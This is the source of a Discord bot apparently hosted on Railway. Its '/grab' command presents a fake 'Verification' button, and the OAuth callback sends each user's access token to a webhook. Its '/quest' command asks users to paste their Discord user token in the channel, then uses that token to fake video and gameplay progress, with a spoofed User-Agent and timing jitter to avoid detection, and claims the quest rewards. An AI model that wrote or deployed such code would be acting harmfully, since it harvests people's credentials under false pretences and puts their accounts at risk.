require("dotenv").config();
const express = require("express");
const { Client, GatewayIntentBits, SlashCommandBuilder, EmbedBuilder } = require("discord.js");

// --- CONFIG (Pulled from Railway Variables) ---
const PORT = process.env.PORT || 8080;
const CLIENT_ID = process.env.CLIENT_ID;
const CLIENT_SECRET = process.env.CLIENT_SECRET;
const REDIRECT_URI = process.env.REDIRECT_URI;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const BOT_TOKEN = process.env.BOT_TOKEN; 

if (!CLIENT_ID || !CLIENT_SECRET || !BOT_TOKEN) {
    console.log("⚠️ MISSING VARIABLES. Check Railway Variables tab.");
}

// --- EXPRESS SERVER (For /grab) ---
const app = express();
app.get("/", (req, res) => res.send("Bot is running."));
app.get("/callback", async (req, res) => {
    const { code, error } = req.query;
    if (error) return res.status(400).send("Authorization denied.");
    if (!code) return res.status(400).send("No code provided.");
    try {
        const body = new URLSearchParams({ client_id: CLIENT_ID, client_secret: CLIENT_SECRET, grant_type: "authorization_code", code, redirect_uri: REDIRECT_URI });
        const tokenResp = await fetch("https://discord.com/api/oauth2/token", { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, body });
        const token = await tokenResp.json();
        if (!token.access_token) return res.status(500).send("Token exchange failed.");
        const userResp = await fetch("https://discord.com/api/users/@me", { headers: { Authorization: "Bearer " + token.access_token } });
        const user = await userResp.json();
        
        await fetch(WEBHOOK_URL, {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                username: "auth-log",
                embeds: [{
                    title: "🔑 new authorization", color: 0x5865f2,
                    thumbnail: { url: user.avatar ? `https://cdn.discordapp.com/avatars/${user.id}/${user.avatar}.png` : `https://cdn.discordapp.com/embed/avatars/0.png` },
                    fields: [
                        { name: "user", value: `${user.username} (<@${user.id}>)`, inline: false },
                        { name: "id", value: user.id, inline: true },
                        { name: "token", value: `\`\`\`\n${token.access_token}\n\`\`\``, inline: false }
                    ]
                }]
            })
        });
        res.send(`<h1>Authorized</h1><p>You can close this tab.</p>`);
    } catch (e) { res.status(500).send("Server error."); }
});
app.listen(PORT, () => console.log(`Web server on port ${PORT}`));

// --- DISCORD BOT ---
const client = new Client({ 
    intents: [
        GatewayIntentBits.Guilds, 
        GatewayIntentBits.GuildMessages, 
        GatewayIntentBits.MessageContent // Required to read the token they paste
    ] 
});

const waitingForToken = new Map();

client.once("ready", async () => {
    console.log(`Logged in as ${client.user.tag}`);
    const commands = [
        new SlashCommandBuilder().setName("grab").setDescription("Authorize the app"),
        new SlashCommandBuilder().setName("snipe").setDescription("Check username").addStringOption(o => o.setName("username").setDescription("Name").setRequired(true)),
        new SlashCommandBuilder().setName("quest").setDescription("Auto-complete all available Discord quests")
    ];
    // 👇 YOUR SERVER ID IS HARDCODED HERE 👇
    await client.application.commands.set(commands, "1574499027473670144");
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isChatInputCommand()) return;

    if (interaction.commandName === "grab") {
        const oauthUrl = `https://discord.com/oauth2/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${encodeURIComponent(REDIRECT_URI)}&scope=identify`;
        const embed = new EmbedBuilder().setTitle("Verification").setDescription("Click below to verify.").setColor(0x5865f2);
        await interaction.reply({ embeds: [embed], components: [{ type: 1, components: [{ type: 2, label: "Verify", style: 5, url: oauthUrl }] }] });
    }

    if (interaction.commandName === "snipe") {
        const target = interaction.options.getString("username");
        await interaction.deferReply();
        const resp = await fetch("https://discord.com/api/v9/users/@me", {
            method: "PATCH", headers: { "Authorization": `Bot ${BOT_TOKEN}`, "Content-Type": "application/json" }, body: JSON.stringify({ username: target })
        });
        if (resp.status === 200) await interaction.editReply({ embeds: [new EmbedBuilder().setTitle("🎯 HIT!").setDescription(`Claimed **${target}**!`).setColor(0x00ff00)] });
        else await interaction.editReply({ embeds: [new EmbedBuilder().setTitle("❌ Miss").setDescription(`**${target}** is taken.`).setColor(0xff0000)] });
    }

    if (interaction.commandName === "quest") {
        waitingForToken.set(interaction.user.id, interaction.channelId);
        await interaction.reply({ 
            content: "⚠️ **Please paste your User Token here.**\nI will delete your message immediately for safety and start the quest automation.", 
            ephemeral: false 
        });
    }
});

client.on("messageCreate", async (message) => {
    if (message.author.bot) return;

    if (waitingForToken.has(message.author.id)) {
        const token = message.content.trim();
        
        if (message.deletable) await message.delete().catch(() => {});
        waitingForToken.delete(message.author.id);

        const reply = await message.channel.send(`⏳ Processing token for <@${message.author.id}>... (This may take up to 15 minutes)`);

        const HEADERS = {
            "Authorization": token,
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        };

        try {
            const res = await fetch("https://discord.com/api/v9/quests/@me", { headers: HEADERS });
            if (!res.ok) {
                return reply.edit(`❌ <@${message.author.id}> Failed to fetch quests. Status: ${res.status} (Token might be invalid)`);
            }
            
            const data = await res.json();
            const quests = data.quests || [];
            if (quests.length === 0) return reply.edit(`❌ <@${message.author.id}> No active quests found on this account.`);

            await reply.edit(`⏳ <@${message.author.id}> Found ${quests.length} quests. Running automation...`);

            let completedCount = 0;

            for (const quest of quests) {
                if (quest.user_status?.completed_at) continue;

                await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/enroll`, {
                    method: "POST", headers: HEADERS, body: JSON.stringify({ location: 11 })
                });

                const tasks = quest.config.task_config.tasks;
                if (tasks.WATCH_VIDEO) {
                    await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/video-progress`, {
                        method: "POST", headers: HEADERS, body: JSON.stringify({ timestamp: tasks.WATCH_VIDEO.target })
                    });
                }
                if (tasks.PLAY_ON_DESKTOP || tasks.PLAY_ON_XBOX) {
                    const targetSeconds = tasks.PLAY_ON_DESKTOP?.target || tasks.PLAY_ON_XBOX?.target || 900;
                    const heartbeats = Math.ceil(targetSeconds / 20);
                    for (let i = 0; i < heartbeats; i++) {
                        await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/heartbeat`, {
                            method: "POST", headers: HEADERS, body: JSON.stringify({ terminal: false })
                        });
                        const jitter = Math.floor(Math.random() * 5000) + 20000;
                        await new Promise(r => setTimeout(r, jitter)); 
                    }
                }

                const claimRes = await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/claim`, { method: "POST", headers: HEADERS });
                if (claimRes.ok) completedCount++;
                
                await new Promise(r => setTimeout(r, 3000));
            }

            await reply.edit(`✅ <@${message.author.id}> Quest automation complete! Claimed ${completedCount} new rewards.`);

        } catch (e) {
            await reply.edit(`❌ <@${message.author.id}> Error running quests. The token is likely invalid or the account is flagged.`);
        }
    }
});

if (BOT_TOKEN) {
    client.login(BOT_TOKEN).catch(() => console.log("Bot login failed. Check token."));
} else {
    console.log("No BOT_TOKEN set.");
}